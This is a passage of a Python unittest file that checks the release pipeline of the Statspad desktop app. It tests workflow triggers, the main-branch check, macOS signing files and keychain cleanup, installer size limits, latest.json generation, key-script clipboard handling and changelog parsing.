                (head + tail.replace("actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
                                     "actions/cache@cf430e030ddbb5b0abf93d22962f4752f3646cd9", 1), "mac-sign job uses")):
            with self.subTest(why=why):
                self.assert_refused(tag, text, [bad], why)

    def test_the_release_runs_on_a_version_tag_only(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        on = 'on:\n  push:\n    tags: ["v*"]\n'
        self.assertEqual(text.count(on), 1)
        self.assert_refused(tag, text, [
            text.replace(on, on + "  pull_request:\n"),
            text.replace(on, on + "  pull_request_target:\n"),
            text.replace(on, on + "  workflow_dispatch:\n"),
            text.replace(on, 'on:\n  push:\n    tags: ["v*"]\n    branches: [main]\n'),
        ], "trigger must be exactly")

    def test_only_a_commit_on_main_is_released(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        test = 'git merge-base --is-ancestor "$GITHUB_SHA" origin/main'
        self.assertEqual(text.count(test), 1)
        self.assert_refused(tag, text, [
            text.replace(test, "true"),
            text.replace(test, test + " || true"),
            text.replace("          fetch-depth: 0 ", "          fetch-depth: 1 "),
            text.replace("      - name: The tagged commit is on main", "      - if: false\n        name: x"),
        ], "tagged commit is on main")
        self.assert_refused(tag, text, [text.replace("    needs: check\n", "")], "must have `needs: check`")
        self.assert_refused(tag, text, [text.replace("    needs: build\n", "    needs: build\n    if: always()\n")],
                            "must have `needs: build`")

    def test_the_mac_signing_files(self):
        import plistlib
        self.assertRegex((ROOT / "packaging" / "mac-sign-cert.sha1").read_text(encoding="ascii").strip(),
                         r"^[0-9A-F]{40}$")
        app = plistlib.loads((TAURI / "entitlements.plist").read_bytes())
        server = plistlib.loads((TAURI / "entitlements-server.plist").read_bytes())
        self.assertEqual(set(server) - set(app), {"com.apple.security.cs.disable-library-validation",
                                                  "com.apple.security.cs.allow-unsigned-executable-memory"})
        sh = (ROOT / "packaging" / "mac-sign.sh").read_bytes()
        self.assertNotIn(b"\r", sh, "a shell script: LF only")
        self.assertIn(b'security import "$p12" -k "$KC" -x ', sh, "the imported key must not be extractable")
        for line in sh.decode("utf-8").splitlines():                  # --deep only to check, never to sign
            if "--deep" in line and not line.lstrip().startswith("#"):
                self.assertIn("--verify", line)

    @unittest.skipUnless(os.name == "posix", "a shell script, run on macOS and Linux")
    def test_the_signing_cleanup_deletes_the_keychain_even_if_another_step_fails(self):
        for failing in ("list-keychains", "delete-keychain", None):
            with self.subTest(failing=failing), tempfile.TemporaryDirectory() as d:
                tmp = Path(d)
                stub = tmp / "security"                    # stands in for macOS's `security`
                stub.write_text('#!/bin/sh\n[ "$1" = "%s" ] && exit 1\n'
                                '[ "$1" = delete-keychain ] && rm -f "$2"\nexit 0\n' % failing, encoding="ascii")
                stub.chmod(0o755)
                keychain = tmp / "statspad-sign.keychain-db"
                keychain.write_bytes(b"x")
                (tmp / "statspad-sign.keychains").write_text("/login.keychain-db\n", encoding="ascii")
                run = subprocess.run(["sh", str(ROOT / "packaging" / "mac-sign.sh"), "cleanup"], capture_output=True,
                                     env={**os.environ, "RUNNER_TEMP": d, "PATH": d + os.pathsep + os.environ["PATH"]})
                self.assertFalse(keychain.exists())
                self.assertEqual(run.returncode != 0, failing is not None, run.stderr)

    def test_no_other_workflow_runs_in_the_mac_signing_environment(self):
        tag, _ = self.ready()
        (self.tmp / ".github" / "workflows" / "x.yml").write_text(
            "jobs:\n  x:\n    environment: mac-sign\n", encoding="utf-8")
        self.assertTrue(any("x.yml runs a job in the environment" in p for p in release_check.problems(tag, self.tmp)))

    def test_an_installer_the_app_would_refuse_for_its_size_is_refused(self):
        rust = (TAURI / "src" / "updates.rs").read_text(encoding="utf-8")
        m = re.search(r"^pub const MAX_DOWNLOAD: u64 = ([\d *]+);", rust, re.M)
        size = 1
        for n in m.group(1).split("*"):
            size *= int(n)
        self.assertEqual(release_check.MAX_INSTALLER, size, "the same limit as the app's download")
        self.assertEqual(self.latest(entries()), [])
        with mock.patch.object(release_check, "MAX_INSTALLER", (FIXTURES / "payload.bin").stat().st_size - 1):
            found = self.latest(entries())
        for name in ("windows-x86_64", "darwin-aarch64"):
            self.assertTrue(any(name in p and "larger than" in p for p in found), found)

    def test_latest_json_tool_writes_what_the_check_accepts(self):
        from tools import latest_json
        repo = "https://github.com/OWNER/statspad"
        setup, app = self.tmp / "Statspad-Setup-0.9.0.exe", self.tmp / "Statspad-0.9.0-aarch64.app.tar.gz"
        for f in (setup, app):
            f.write_bytes((FIXTURES / "payload.bin").read_bytes())
            Path(str(f) + ".sig").write_text(SIG_090 + "\n", encoding="utf-8")
        win, mac = "windows-x86_64=%s" % setup, "darwin-aarch64=%s" % app
        self.assertEqual(latest_json.main(["0.9.0", repo, win, mac]), 0)
        data = json.loads((self.tmp / "latest.json").read_text(encoding="utf-8"))
        self.assertEqual({k: v["url"] for k, v in data["platforms"].items()},
                         {k: v["url"] for k, v in entries().items()})
        self.assertEqual(release_check.latest_problems(self.tmp / "latest.json", "v0.9.0", repo, pubkey=TEST_PUBKEY),
                         [])
        with mock.patch("sys.stderr"):
            for args, code in ((["0.9.0", repo, "darwin-aarch64=%s" % setup], 1),        # the .exe for a Mac
                               (["0.9.0", repo, "windows-x86_64=%s" % app], 1),
                               (["0.9.0", repo, "linux-x86_64=%s" % app], 1),
                               (["0.9.0", repo, str(setup)], 2),                          # no platform named
                               (["0.9.0", repo, win, win], 2),
                               (["0.9.0", repo], 2)):
                self.assertEqual(latest_json.main(args), code, args)
            Path(str(app) + ".sig").write_text("", encoding="utf-8")
            self.assertEqual(latest_json.main(["0.9.0", repo, win, mac]), 1)

    def test_only_the_real_identity_can_be_released(self):
        tag, conf = self.ready()
        for field, bad in (("identifier", "io.github.bkapk.statspad.dev"), ("productName", "Statspad Dev"),
                           ("mainBinaryName", "statspad-dev-app"), ("identifier", None)):
            c = json.loads(json.dumps(conf))
            if bad is None:
                c.pop(field, None)
            else:
                c[field] = bad
            self.write_conf(c)
            found = [p for p in release_check.problems(tag, self.tmp) if field in p]
            self.assertEqual(len(found), 1, (field, bad))
        # the proposed dev identity overlay (packaging/dev-identity.json), merged as Tauri merges --config
        dev = ROOT / "packaging" / "dev-identity.json"
        if dev.is_file():
            c = json.loads(json.dumps(conf))
            c.update({k: v for k, v in json.loads(dev.read_text(encoding="utf-8")).items() if k in c})
            self.write_conf(c)
            self.assertTrue(any("identifier" in p for p in release_check.problems(tag, self.tmp)))
        self.write_conf(conf)
        self.assertEqual(release_check.problems(tag, self.tmp), [])

    def test_features_parser(self):
        text = '[package]\nname = "x"\n\n[features]\ndefault = ["a"]\na = ["b"]\nb = []\n\n[dependencies]\nc = "1"\n'
        self.assertEqual(release_check.features(text), {"default": ["a"], "a": ["b"], "b": []})
        self.assertEqual(release_check.default_features(text), {"a", "b"})
        self.assertEqual(release_check.default_features('[package]\nname = "x"\n'), set())

    def test_key_id(self):
        self.assertIsNone(release_check.key_id("not base64!"))
        self.assertIsNone(release_check.key_id("aGVsbG8="))


class KeyScript(unittest.TestCase):
    """packaging/new-release-key.ps1, read as text (it is never run by the tests: it makes and copies real keys)."""

    def setUp(self):
        self.text = (ROOT / "packaging" / "new-release-key.ps1").read_text(encoding="utf-8")

    def test_a_copied_secret_stays_out_of_clipboard_history_and_sync(self):
        self.assertNotIn("Set-Clipboard", self.text)
        for fmt in ("ExcludeClipboardContentFromMonitorProcessing", "CanIncludeInClipboardHistory",
                    "CanUploadToCloudClipboard"):
            self.assertIn(f'"{fmt}"', self.text)
        self.assertIn("[Windows.Forms.Clipboard]::SetDataObject($data", self.text)
        self.assertIn("[Windows.Forms.Clipboard]::Clear()", self.text)

    def test_generate_wont_replace_a_trusted_release_key_without_force(self):
        self.assertRegex(self.text, r"\[switch\]\$Force")
        self.assertIn('$TestKeyId = "70A5CAA12CCF098F"', self.text)
        self.assertRegex(self.text, r"\$trusted -ne \$TestKeyId -and -not \$Force\) \{\s*throw")
        # the guard runs before the key is made
        self.assertLess(self.text.index("-not $Force"), self.text.index("signer generate"))

    def test_the_generator_runs_without_npx(self):
        line = next(s for s in self.text.splitlines()
                    if "signer generate" in s and not s.lstrip().startswith("#") and "throw" not in s)
        self.assertTrue(line.lstrip().startswith(r"node node_modules\@tauri-apps\cli\tauri.js "), line)


class Notes(unittest.TestCase):
    TEXT = "# Changelog\n\n## [Unreleased]\n\n## [0.2.0] - 2027-01-01\n\n### Fixed\n\n- A thing.\n\n" \
           "## [0.1.0] - 2026-12-20\n\nFirst.\n\n## [0.0.9]\n"

    def test_one_section(self):
        self.assertEqual(release_notes.section(self.TEXT, "0.2.0"), "### Fixed\n\n- A thing.")
        self.assertEqual(release_notes.section(self.TEXT, "0.1.0"), "First.")

    def test_missing_or_empty_is_none(self):
        self.assertIsNone(release_notes.section(self.TEXT, "0.3.0"))
        self.assertIsNone(release_notes.section(self.TEXT, "0.0.9"))
        self.assertIsNone(release_notes.section(self.TEXT, "0.1"), "no prefix match")

    def test_the_changelog_has_the_current_release(self):
        v = re.sub(r"\.dev\d+$", "", __version__)
        self.assertTrue(release_notes.section((ROOT / "CHANGELOG.md").read_text(encoding="utf-8"), v))


class Entry(unittest.TestCase):
    """packaging/entry.py: the frozen server flushes every line into the tray app's pipe."""
    def setUp(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location("statspad_entry", ROOT / "packaging" / "entry.py")
        self.entry = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(self.entry)

    def test_a_pipe_becomes_line_buffered(self):
        import io
        pipe = io.TextIOWrapper(io.BytesIO(), encoding="utf-8")
        self.assertFalse(pipe.line_buffering)
        self.entry.line_buffered((pipe, None))       # no stderr (a windowless program) is fine
        self.assertTrue(pipe.line_buffering)

    def test_a_console_is_left_alone(self):
        import io

        class Console(io.TextIOWrapper):
            def isatty(self):
                return True
        con = Console(io.BytesIO(), encoding="utf-8")
        self.entry.line_buffered((con,))
        self.assertFalse(con.line_buffering)


if __name__ == "__main__":
    unittest.main()
